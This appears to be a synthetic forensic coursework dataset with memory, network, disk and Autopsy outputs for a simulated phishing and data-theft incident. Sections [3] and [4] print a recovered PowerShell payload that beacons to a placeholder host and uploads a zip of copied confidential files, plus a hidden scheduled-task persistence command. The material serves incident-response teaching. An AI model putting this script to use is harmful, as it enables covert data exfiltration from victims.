[1] PROCESS LIST - windows.pslist / correlated EDR cache
PID   PPID  Start (BST)   Process               Image / Notes
4     0     boot          System                C:\Windows\System32\ntoskrnl.exe
676   4     07:56:03      smss.exe              C:\Windows\System32\smss.exe
812   764   07:56:07      csrss.exe             C:\Windows\System32\csrss.exe
924   764   07:56:08      wininit.exe            C:\Windows\System32\wininit.exe
1012  924   07:56:09      services.exe           C:\Windows\System32\services.exe
1056  924   07:56:09      lsass.exe              C:\Windows\System32\lsass.exe
1440  1012  07:56:12      svchost.exe            C:\Windows\System32\svchost.exe
2208  1012  08:03:44      explorer.exe           C:\Windows\explorer.exe
3496  2208  08:07:11      OneDrive.exe           C:\Program Files\Microsoft OneDrive\OneDrive.exe
4116  2208  08:09:32      OUTLOOK.EXE            C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE
4680  4116  08:47:52      msedge.exe             C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe
4728  4680  08:47:53      msedge.exe             Renderer child
4860  4680  08:47:54      msedge.exe             Network service child
5392  2208  08:10:28      Teams.exe              C:\Users\lpatel\AppData\Local\Microsoft\Teams\current\Teams.exe
6124  2208  08:50:22      powershell.exe         TERMINATED by EDR at 09:38:17 BST; record recovered from EDR cache
6212  6124  08:50:23      conhost.exe            TERMINATED; stale process object fragment
6880  6124  09:09:12      7z.exe                 TERMINATED; command line recovered
7044  1012  08:12:01      SearchIndexer.exe      C:\Windows\System32\SearchIndexer.exe
7356  1012  08:18:46      MsMpEng.exe            Microsoft Defender
8120  1012  08:35:05      WmiPrvSE.exe           C:\Windows\System32\wbem\WmiPrvSE.exe
8424  2208  08:41:19      notepad.exe            C:\Windows\System32\notepad.exe

[2] PROCESS TREE / PARENT-CHILD CORRELATION
OUTLOOK.EXE (4116)
  -> msedge.exe (4680) at 08:47:52 BST
explorer.exe (2208)
  -> powershell.exe (6124) at 08:50:22 BST  [EDR cached record]
       -> conhost.exe (6212)
       -> 7z.exe (6880) at 09:09:12 BST

Analyst caution: explorer.exe as parent does not identify which user action launched PowerShell. Correlate with browser/download artefacts.

[3] SELECTED COMMAND LINES - windows.cmdline / EDR cache
3496 OneDrive.exe /background
4680 msedge.exe --single-argument C:\Users\lpatel\Downloads\Tender_Clarification_Viewer.lnk
6124 powershell.exe -NoLogo -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand JABjAD0AJwBoAHQAdABwAHMAOgAvAC8AdABlAGwAZQBtAGUAdAByAHkALQBzAHkAbgBjAC4AZQB4AGEAbQBwAGwAZQAvAGEAcABpAC8AdgAyAC8AYwBoAGUAYwBrACcAOwAKACQAegA9ACIAJABlAG4AdgA6AEwATwBDAEEATABBAFAAUABEAEEAVABBAFwAVABlAG0AcABcAFMATQBSAF8AVABlAG4AZABlAHIAXwAyADAAMgA2AC0AMAA5AC0AMQA3AC4AegBpAHAAIgA7AAoAJAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AdgBhAHUAbAB0AHMAaABhAHIAZQAtAGYAaQBsAGUAcwAuAGUAeABhAG0AcABsAGUALwB1AHAAbABvAGEAZAAvAHMAZQBzAHMAaQBvAG4ALwA0AGQAOABjADIAJwA7AAoAUwB0AGEAcgB0AC0AUwBsAGUAZQBwACAALQBTAGUAYwBvAG4AZABzACAANAA1ADsACgBJAG4AdgBvAGsAZQAtAFcAZQBiAFIAZQBxAHUAZQBzAHQAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACAALQBVAHIAaQAgACQAYwAgAHwAIABPAHUAdAAtAE4AdQBsAGwAOwAKAGkAZgAoAFQAZQBzAHQALQBQAGEAdABoACAAJAB6ACkAewBJAG4AdgBvAGsAZQAtAFIAZQBzAHQATQBlAHQAaABvAGQAIAAtAFUAcgBpACAAJAB1ACAALQBNAGUAdABoAG8AZAAgAFAAdQB0ACAALQBJAG4ARgBpAGwAZQAgACQAegAgAC0AQwBvAG4AdABlAG4AdABUAHkAcABlACAAJwBhAHAAcABsAGkAYwBhAHQAaQBvAG4ALwBvAGMAdABlAHQALQBzAHQAcgBlAGEAbQAnAH0A
6880 7z.exe a -tzip "C:\Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip" "C:\Users\lpatel\AppData\Local\Temp\NSAE_work\*"
8424 notepad.exe C:\Users\lpatel\Documents\meeting-notes.txt

[4] DECODED POWERSHELL FRAGMENT - recovered from ScriptBlock cache
$c='https://telemetry-sync.example/api/v2/check';
$z="$env:LOCALAPPDATA\Temp\SMR_Tender_2026-09-17.zip";
$u='https://vaultshare-files.example/upload/session/4d8c2';
Start-Sleep -Seconds 45;
Invoke-WebRequest -UseBasicParsing -Uri $c | Out-Null;
if(Test-Path $z){Invoke-RestMethod -Uri $u -Method Put -InFile $z -ContentType 'application/octet-stream'}

Additional recovered fragments:
- Copy-Item "\\FILES-SRV1\NorthSea\Tender\NSAE_Tender_Pricing_v7.xlsx" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Copy-Item "\\FILES-SRV1\NorthSea\Engineering\WTG_Cable_Route_RevC.dwg" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Copy-Item "\\FILES-SRV1\NorthSea\PMO\Risk_Register_Internal.xlsx" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Copy-Item "\\FILES-SRV1\NorthSea\Tender\Bid_Strategy_Notes.docx" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Copy-Item "\\FILES-SRV1\NorthSea\Commercial\Supplier_Discount_Schedule.xlsx" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Remove-Item "$env:LOCALAPPDATA\Temp\NSAE_work" -Recurse -Force   [command fragment only; execution not independently confirmed]

[5] NETWORK CONNECTIONS - windows.netscan / cached socket records
PID    Local endpoint             Remote endpoint              State / Notes
4680   10.24.16.57:53301              198.51.100.77:443            CLOSED - secure-greengrid.example
6124   10.24.16.57:53312              203.0.113.44:443             CLOSED - telemetry-sync.example
6124   10.24.16.57:53405              203.0.113.44:443             CLOSED - repeated short TLS sessions
6124   10.24.17.57:53408               203.0.113.44:443             CLOSED - record cached after wired isolation
6124   10.24.16.57:53701              192.0.2.145:443              CLOSED - vaultshare-files.example
6124   10.24.16.57:53722              192.0.2.145:443              CLOSED - second TLS session / resume candidate
3496   10.24.16.57:53019              192.0.2.40:443               ESTABLISHED - corporate SharePoint/OneDrive service
5392   10.24.16.57:53101              192.0.2.30:443               ESTABLISHED - Teams CDN

[6] FILE / HANDLE ARTEFACTS - windows.filescan + EDR cache
- C:\Users\lpatel\Downloads\Tender_Clarification_Viewer.zip
- C:\Users\lpatel\Downloads\Tender_Clarification_Viewer.lnk
- C:\Users\lpatel\AppData\Roaming\sync.ps1
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\NSAE_Tender_Pricing_v7.xlsx
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\WTG_Cable_Route_RevC.dwg
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\Risk_Register_Internal.xlsx
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\Bid_Strategy_Notes.docx
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\Supplier_Discount_Schedule.xlsx
- C:\Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip

Archive metadata recovered from memory:
  name=SMR_Tender_2026-09-17.zip
  size=48,371,944 bytes
  sha256=88b0f6d88be6e264f741728d8f0c60c3d0b581d3d50f5f9eaf2a2fa0a6c31f24
  central-directory strings include five confidential filenames and one public PDF.

[7] PERSISTENCE / CONFIGURATION ARTEFACTS
A. Scheduled Task cache fragment:
   Path: \Microsoft\Windows\Update\TelemetrySync
   Action: powershell.exe -NoProfile -WindowStyle Hidden -File C:\Users\lpatel\AppData\Roaming\sync.ps1
   Trigger: At logon of SMR\lpatel + repeat every 15 minutes for 4 hours
   Created: 17 Sep 2026 08:54:11 BST
   Status at capture: task object not present in live scheduler; EDR cache records deletion at 09:40:09 BST

B. Registry Run entry (likely legitimate / compare before classifying):
   HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive
   Value: "C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background
   LastWrite: 04 Aug 2026 11:20:42 BST

C. Registry MRU / RecentDocs:
   Tender_Clarification_Viewer.zip
   Tender_Clarification_Viewer.lnk
   SMR_Tender_2026-09-17.zip

[8] BROWSER / EMAIL STRINGS
- file:///C:/Users/lpatel/AppData/Local/Microsoft/Windows/INetCache/Content.Outlook/.../Tender_Clarification_17Sep.html
- https://secure-greengrid.example/review?ref=RNL-4821
- https://secure-greengrid.example/d/Tender_Clarification_Viewer.zip
- referrer=attachment://Tender_Clarification_17Sep.html
- page-title="GreenGrid Secure Tender Review"
- downloaded-file="C:\Users\lpatel\Downloads\Tender_Clarification_Viewer.zip"
- SmartScreen reputation: unknown / first-seen

[9] TOKEN / SESSION STRINGS (SYNTHETIC - REDACT IN STUDENT REPORTS)
- X-Upload-Session: 4d8c2-7f21-b9aa
- Authorization: Bearer eyJ0cmFpbmluZyI6InN5bnRoZXRpYyJ9.<REDACTED>
- Cookie: VSSESSID=training-redacted-value
Analyst note: Tokens can be evidentially relevant but should not be reproduced unnecessarily in a report.

[10] MALFIND / SUSPICIOUS MEMORY REGIONS
- powershell.exe PID 6124: no live VAD available at capture because process terminated.
- msedge.exe PID 4680: normal executable/private regions; no direct injected-code finding in selected scan.
- WmiPrvSE.exe PID 8120: one RWX region flagged heuristically; hash maps to signed EDR sensor plugin in allow-list cache.
Analyst caution: a heuristic hit is not equivalent to malicious injection.

[11] TIMELINE FRAGMENTS (BST)
08:47:52 - Outlook-associated HTML attachment opened; Edge launched.
08:48:03 - Browser established TLS to secure-greengrid.example.
08:49:11 - Tender_Clarification_Viewer.zip downloaded.
08:50:22 - Suspicious powershell.exe started (EDR cached record).
08:54:11 - TelemetrySync scheduled task created.
08:55-09:04 - Several confidential files read from FILES-SRV1.
09:09:12 - 7z.exe started to create SMR_Tender_2026-09-17.zip.
09:11:33 - Archive creation recorded by EDR.
09:13:17 - First large TLS upload flow to vaultshare-files.example (network source uses UTC 08:13:17).
09:20:05 - DLP high-severity alert generated (network source uses UTC 08:20:05).
09:31:02 - Wired switch port quarantined.
09:32:25 - Wi-Fi lease renewed for the same workstation.
09:38:17 - powershell.exe terminated by EDR operator.
09:39:02 - sync.ps1 quarantined by EDR.
09:40:09 - scheduled task removed by automated remediation.
09:47:30 - EDR full network containment applied.
10:02:14 - Memory acquisition started.
10:05:51 - Memory acquisition completed.

[12] ANALYST QUESTIONS / CAUTIONS
- Which network sessions are best supported as C2, and which are routine business traffic?
- Does the available evidence prove that the 48,371,944-byte archive was completely exfiltrated? State the strongest defensible conclusion and limitations.
- Separate the suspicious TelemetrySync task from legitimate startup artefacts.
- Account for the UTC/BST difference when building a consolidated timeline.
- Consider how process termination, file quarantine and scheduled-task deletion before memory/disk acquisition affect evidential completeness.

Suggested Volatility3 starting points:
  windows.pslist
  windows.pstree
  windows.cmdline
  windows.netscan
  windows.filescan
  windows.registry.hivelist
  windows.registry.printkey
  windows.malfind

Training notice: This is a synthetic artefact; no live credentials, malware or external systems are present.

~~~

**PCAP capture metadata**

~~~text
File name:           /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng
File type:           Wireshark/... - pcapng
File encapsulation:  Ethernet
File timestamp precision:  microseconds (6)
Packet size limit:   file hdr: (not set)
Packet size limit:   inferred: 128 bytes
Number of packets:   34 k
File size:           5573 kB
Data size:           52 MB
Capture duration:    4195.090000 seconds
First packet time:   2026-09-17 07:36:12.000000
Last packet time:    2026-09-17 08:46:07.090000
Data byte rate:      12 kBps
Data bit rate:       100 kbps
Average packet size: 1510.07 bytes
Average packet rate: 8 packets/s
SHA256:              6a02dac05ee12a1421cb9c4e57432892ba9613f2ba508214e15bc00a8bd43cca
SHA1:                5cec76f52da84326ac5c4709087e79dfc80b967b
Strict time order:   True
Number of interfaces in file: 1
Interface #0 info:
                     Encapsulation = Ethernet (1 - ether)
                     Capture length = 128
                     Time precision = microseconds (6)
                     Time ticks per second = 1000000
                     Number of stat entries = 0
                     Number of packets = 34857

~~~

**Protocol hierarchy**

~~~text

===================================================================
Protocol Hierarchy Statistics
Filter: 

eth                                      frames:34857 bytes:52636489
  ip                                     frames:34857 bytes:52636489
    udp                                  frames:14 bytes:1288
      dns                                frames:14 bytes:1288
    tcp                                  frames:34843 bytes:52635201
      http                               frames:6 bytes:1003
        _ws.short                        frames:5 bytes:793
        data-text-lines                  frames:1 bytes:210
          _ws.short                      frames:1 bytes:210
      tls                                frames:34788 bytes:52631552
        _ws.short                        frames:34788 bytes:52631552
===================================================================

~~~

**TCP conversations**

~~~text
================================================================================
TCP Conversations
Filter:<No Filter>
                                                           |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                                           | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
10.24.16.57:53701          <-> 192.0.2.145:443                  1 54 bytes    22268 33 MB       22269 33 MB      2225.000000000       225.0000
10.24.16.57:53722          <-> 192.0.2.145:443                  1 54 bytes    11061 16 MB       11062 16 MB      2466.000000000       109.0000
10.24.17.57:54111          <-> 192.0.2.145:443                  1 54 bytes     1440 2174 kB      1441 2174 kB    3479.000000000        33.0000
10.24.16.57:53210          <-> 198.51.100.77:80                 2 264 bytes       3 256 bytes       5 520 bytes   715.000000000         0.0800
10.24.16.57:53211          <-> 198.51.100.77:80                 2 195 bytes       3 328 bytes       5 523 bytes   752.000000000         0.0800
10.24.16.57:53212          <-> 198.51.100.77:80                 2 201 bytes       3 245 bytes       5 446 bytes   779.000000000         0.0800
10.24.16.57:53312          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes   892.000000000         0.0900
10.24.16.57:53400          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  1194.000000000         0.0900
10.24.16.57:53401          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  1490.000000000         0.0900
10.24.16.57:53402          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  1797.000000000         0.0900
10.24.16.57:53403          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  2093.000000000         0.0900
10.24.16.57:53404          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  2399.000000000         0.0900
10.24.16.57:53405          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  2694.000000000         0.0900
10.24.60.19:55001          <-> 198.51.100.199:443               2 328 bytes       2 328 bytes       4 656 bytes  2698.000000000         0.0900
10.24.16.57:53888          <-> 198.51.100.201:443               2 328 bytes       2 328 bytes       4 656 bytes  2726.000000000         0.0900
10.24.16.57:53406          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  2996.000000000         0.0900
10.24.16.57:53407          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  3297.000000000         0.0900
10.24.17.57:53408          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  3592.000000000         0.0900
10.24.17.57:53409          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  3900.000000000         0.0900
10.24.17.57:53410          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  4195.000000000         0.0900
================================================================================

~~~

**Upload flow summary**

~~~text
tcp_stream,source_ip,destination_ip,first_packet_utc,last_packet_utc,tcp_payload_bytes,payload_packets
8,10.24.16.57,192.0.2.145,2026-09-17T08:13:17.010105+00:00,2026-09-17T08:17:01.989895+00:00,32505856,22265
10,10.24.16.57,192.0.2.145,2026-09-17T08:17:18.009856+00:00,2026-09-17T08:19:06.990144+00:00,16143832,11058
16,10.24.17.57,192.0.2.145,2026-09-17T08:34:11.022949+00:00,2026-09-17T08:34:43.977051+00:00,2097152,1437

~~~

**Beacon interval analysis**

~~~text
Unique initial TCP SYN streams to 203.0.113.44: 12
01 2026-09-17T07:51:04+00:00 10.24.16.57 -> 203.0.113.44
02 2026-09-17T07:56:06+00:00 10.24.16.57 -> 203.0.113.44
03 2026-09-17T08:01:02+00:00 10.24.16.57 -> 203.0.113.44
04 2026-09-17T08:06:09+00:00 10.24.16.57 -> 203.0.113.44
05 2026-09-17T08:11:05+00:00 10.24.16.57 -> 203.0.113.44
06 2026-09-17T08:16:11+00:00 10.24.16.57 -> 203.0.113.44
07 2026-09-17T08:21:06+00:00 10.24.16.57 -> 203.0.113.44
08 2026-09-17T08:26:08+00:00 10.24.16.57 -> 203.0.113.44
09 2026-09-17T08:31:09+00:00 10.24.16.57 -> 203.0.113.44
10 2026-09-17T08:36:04+00:00 10.24.17.57 -> 203.0.113.44
11 2026-09-17T08:41:12+00:00 10.24.17.57 -> 203.0.113.44
12 2026-09-17T08:46:07+00:00 10.24.17.57 -> 203.0.113.44
Intervals seconds: 302.0, 296.0, 307.0, 296.0, 306.0, 295.0, 302.0, 301.0, 295.0, 308.0, 295.0
Mean interval seconds: 300.27
Range seconds: 295.0-308.0

~~~

**Disk partition layout**

~~~text
DOS Partition Table
Offset Sector: 0
Units are in 512-byte sectors

      Slot      Start        End          Length       Description
000:  Meta      0000000000   0000000000   0000000001   Primary Table (#0)
001:  -------   0000000000   0000002047   0000002048   Unallocated
002:  000:000   0000002048   0000065535   0000063488   Win95 FAT16 (0x0e)

~~~

**Disk filesystem metadata**

~~~text
FILE SYSTEM INFORMATION
--------------------------------------------
File System Type: FAT16

OEM Name: MSWIN4.1
Volume ID: 0x26091744
Volume Label (Boot Sector): SMR_EVID26 
Volume Label (Root Directory): SMR_EVID26 
File System Type Label: FAT16   

Sectors before file system: 2048

File System Layout (in sectors)
Total Range: 0 - 63487
* Reserved: 0 - 0
** Boot Sector: 0
* FAT 0: 1 - 62
* FAT 1: 63 - 124
* Data Area: 125 - 63487
** Root Directory: 125 - 156
** Cluster Area: 157 - 63484
** Non-clustered: 63485 - 63487

METADATA INFORMATION
--------------------------------------------
Range: 2 - 1013814
Root Directory: 2

CONTENT INFORMATION
--------------------------------------------
Sector Size: 512
Cluster Size: 2048
Total Cluster Range: 2 - 15833

FAT CONTENTS (in sectors)
--------------------------------------------
157-160 (4) -> EOF
161-164 (4) -> EOF
165-168 (4) -> EOF
169-172 (4) -> EOF
173-176 (4) -> EOF
177-180 (4) -> EOF
181-184 (4) -> EOF
185-188 (4) -> EOF
189-192 (4) -> EOF
193-196 (4) -> EOF
197-200 (4) -> EOF
201-204 (4) -> EOF
205-208 (4) -> EOF
209-212 (4) -> EOF
217-220 (4) -> EOF
221-224 (4) -> EOF
225-228 (4) -> EOF
229-232 (4) -> EOF
233-236 (4) -> EOF
237-240 (4) -> EOF
241-244 (4) -> EOF
245-248 (4) -> EOF
249-252 (4) -> EOF
257-260 (4) -> EOF

~~~

**Disk file entries**

~~~text
d/d 4:	USERS
d/d 517:	USERS/LPATEL
d/d 582:	USERS/LPATEL/Downloads
r/r 648:	USERS/LPATEL/Downloads/Tender_Clarification_Viewer.zip
d/d 583:	USERS/LPATEL/APPDATA
d/d 773:	USERS/LPATEL/APPDATA/LOCAL
d/d 837:	USERS/LPATEL/APPDATA/LOCAL/TEMP
r/r 903:	USERS/LPATEL/APPDATA/LOCAL/TEMP/SMR_Tender_2026-09-17.zip
d/d 839:	USERS/LPATEL/APPDATA/LOCAL/Microsoft
d/d 1029:	USERS/LPATEL/APPDATA/LOCAL/Microsoft/WINDOWS
d/d 1094:	USERS/LPATEL/APPDATA/LOCAL/Microsoft/WINDOWS/INetCache
d/d 1159:	USERS/LPATEL/APPDATA/LOCAL/Microsoft/WINDOWS/INetCache/Content.Outlook
r/r 1224:	USERS/LPATEL/APPDATA/LOCAL/Microsoft/WINDOWS/INetCache/Content.Outlook/Tender_Clarification_17Sep.html
d/d 774:	USERS/LPATEL/APPDATA/ROAMING
r/r * 1349:	USERS/LPATEL/APPDATA/ROAMING/_YNC.PS1
r/r 1352:	USERS/LPATEL/APPDATA/ROAMING/OneDriveStartup.lnk
d/d 585:	USERS/LPATEL/Documents
r/r 1543:	USERS/LPATEL/Documents/ProjectNotes.txt
v/v 1013811:	$MBR
v/v 1013812:	$FAT1
v/v 1013813:	$FAT2
d/d 5:	WINDOWS
d/d 1669:	WINDOWS/SYSTEM32
d/d 1733:	WINDOWS/SYSTEM32/TASKS
d/d 1798:	WINDOWS/SYSTEM32/TASKS/Microsoft
d/d 1861:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS
d/d 1925:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS/UPDATE
r/r * 1990:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS/UPDATE/TelemetrySync
r/r 1992:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS/UPDATE/EdgeUpdate
V/V 1013814:	$OrphanFiles

~~~

**Deleted disk entries**

~~~text
r/r * 1349:	USERS/LPATEL/APPDATA/ROAMING/_YNC.PS1
r/r * 1990:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS/UPDATE/TelemetrySync

~~~

**Autopsy execution and case status**

~~~text
Autopsy executable: /opt/autopsy/autopsy-4.23.1/bin/autopsy
Autopsy package version: 4.23.1 (release archive SHA-256 verified during installation)
Disk image: /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd
Disk image size: 33554432 bytes
openjdk version "17.0.21.1" 2026-11-17
OpenJDK Runtime Environment (build 17.0.21.1+2-1-24.04.1-Ubuntu)
OpenJDK 64-Bit Server VM (build 17.0.21.1+2-1-24.04.1-Ubuntu, mixed mode, sharing)
LD_LIBRARY_PATH=/usr/lib:/usr/lib/x86_64-linux-gnu:/usr/local/lib:/usr/local/lib/x86_64-linux-gnu:/usr/lib/jni:/usr/lib/x86_64-linux-gnu/jni:
	libvmdk.so.1 (libc6,x86-64) => /lib/x86_64-linux-gnu/libvmdk.so.1
	libvmdk.so (libc6,x86-64) => /lib/x86_64-linux-gnu/libvmdk.so
	libvhdi.so.1 (libc6,x86-64) => /lib/x86_64-linux-gnu/libvhdi.so.1
	libvhdi.so (libc6,x86-64) => /lib/x86_64-linux-gnu/libvhdi.so
	libtsk_jni.so.0 (libc6,x86-64) => /lib/libtsk_jni.so.0
	libtsk_jni.so (libc6,x86-64) => /lib/libtsk_jni.so
	libtsk.so.23 (libc6,x86-64) => /lib/libtsk.so.23
	libtsk.so.19 (libc6,x86-64) => /lib/x86_64-linux-gnu/libtsk.so.19
	libtsk.so (libc6,x86-64) => /lib/libtsk.so
	libewf.so.2 (libc6,x86-64) => /lib/x86_64-linux-gnu/libewf.so.2
	libewf.so (libc6,x86-64) => /lib/x86_64-linux-gnu/libewf.so
	libafflib.so.0 (libc6,x86-64) => /lib/x86_64-linux-gnu/libafflib.so.0
	libafflib.so (libc6,x86-64) => /lib/x86_64-linux-gnu/libafflib.so
Autopsy command-line profile probe exit code: 1
Autopsy command-line startup did not complete the profile-list test; see results/61-67 and diagnostic screenshot.
Continuing to native case validation; the actual case and ingest commands determine success.
Autopsy native case: /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/StMarys_INC_2026_441.aut
Autopsy initial list-data-sources exit code: 0
Autopsy data-source object ID: 1
Autopsy ingest exit code: 0
Autopsy command-line ingest completed.
Autopsy GUI capture exit code: 0
Autopsy GUI case screenshot verified: /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/screenshots/Autopsy_case_open_in_gui.png

~~~

**Autopsy data-source listing**

~~~text
WARNING: Unknown module: javafx.base specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-opens
2026-12-04T12:00:06.962427956Z main ERROR Log4j API could not find a logging provider.

(java:23282): dbind-WARNING **: 12:00:09.585: AT-SPI: Error retrieving accessibility bus address: org.freedesktop.DBus.Error.ServiceUnknown: The name org.a11y.Bus was not provided by any .service files
Processing Autopsy command line options
Completed processing Autopsy command line options
WARNING: A terminally deprecated method in java.lang.System has been called
WARNING: System::setSecurityManager has been called by org.netbeans.TopSecurityManager (file:/opt/autopsy/autopsy-4.23.1/platform/lib/boot.jar)
WARNING: Please consider reporting this to the maintainers of org.netbeans.TopSecurityManager
WARNING: System::setSecurityManager will be removed in a future release
Dismissed Autopsy first-run Information dialog.
Processing 'List All Data Sources' command
Job processing task finished

~~~

**Autopsy ingest console output**

~~~text
WARNING: Unknown module: javafx.base specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-opens
2026-12-04T12:00:42.575652483Z main ERROR Log4j API could not find a logging provider.

(java:23968): dbind-WARNING **: 12:00:43.173: AT-SPI: Error retrieving accessibility bus address: org.freedesktop.DBus.Error.ServiceUnknown: The name org.a11y.Bus was not provided by any .service files
Processing Autopsy command line options
Completed processing Autopsy command line options
WARNING: A terminally deprecated method in java.lang.System has been called
WARNING: System::setSecurityManager has been called by org.netbeans.TopSecurityManager (file:/opt/autopsy/autopsy-4.23.1/platform/lib/boot.jar)
WARNING: Please consider reporting this to the maintainers of org.netbeans.TopSecurityManager
WARNING: System::setSecurityManager will be removed in a future release
Processing 'Run Ingest' command
Job processing task finished

~~~

**Autopsy case inventory**

~~~text
.lock_autopsy.db	14 bytes
Command Output/addDataSource_2026_12_04_04_41_01.json	85 bytes
Command Output/createCase_2026_12_04_04_38_53.json	190 bytes
Command Output/listAllDataSources_2026_12_04_04_43_09.json	85 bytes
Command Output/listAllDataSources_2026_12_04_04_53_47.json	85 bytes
Command Output/listAllDataSources_2026_12_04_08_46_31.json	85 bytes
Command Output/listAllDataSources_2026_12_04_08_53_51.json	85 bytes
Command Output/listAllDataSources_2026_12_04_09_02_37.json	85 bytes
Command Output/listAllDataSources_2026_12_04_10_56_06.json	85 bytes
Command Output/listAllDataSources_2026_12_04_12_00_25.json	85 bytes
Config/CasePreferences.properties	56 bytes
Log/autopsy.log.0	4795 bytes
Log/autopsy.log.0.lck	0 bytes
Log/autopsy.log.1	26083 bytes
Log/autopsy.log.2	7161 bytes
Log/autopsy.log.3	26088 bytes
Log/autopsy.log.4	7167 bytes
Log/autopsy.log.5	26081 bytes
Log/autopsy.log.6	7162 bytes
Log/autopsy.log.7	26086 bytes
Log/autopsy.log.8	7163 bytes
Log/autopsy.log.9	23761 bytes
ModuleOutput/EFE/19_0_0	133 bytes
ModuleOutput/EFE/19_0_1	132 bytes
ModuleOutput/EFE/30_0_0	117 bytes
ModuleOutput/EFE/30_0_1	113 bytes
ModuleOutput/EFE/30_0_2	108 bytes
ModuleOutput/EFE/30_0_3	108 bytes
ModuleOutput/EFE/30_0_4	116 bytes
ModuleOutput/EFE/30_0_5	100 bytes
ModuleOutput/Image Gallery/drawable.db	65536 bytes
ModuleOutput/Image Gallery/stmarys_inc_2026_441_20261204_043653.properties	32 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-08-54-09-0877/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-08-54-09-0877/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-08-54-09-0877/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-08-54-09-0877/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-09-02-58-0269/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-09-02-58-0269/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-09-02-58-0269/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-09-02-58-0269/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-10-56-40-0257/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-10-56-40-0257/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-10-56-40-0257/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-10-56-40-0257/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-12-00-52-0391/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-12-00-52-0391/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-12-00-52-0391/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-12-00-52-0391/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/RecentActivity/reg_0/regripper-info.txt	0 bytes
ModuleOutput/keywordsearch/data/solr8_schema2.3/index/segments_1	69 bytes
ModuleOutput/keywordsearch/data/solr8_schema2.3/index/write.lock	0 bytes
ModuleOutput/prefetch/Error.txt	0 bytes
ModuleOutput/prefetch/Output.txt	0 bytes
SolrCore.properties	338 bytes
StMarys_INC_2026_441.aut	753 bytes
autopsy.db	532480 bytes

~~~

## Appendix C. Genuine application screenshots

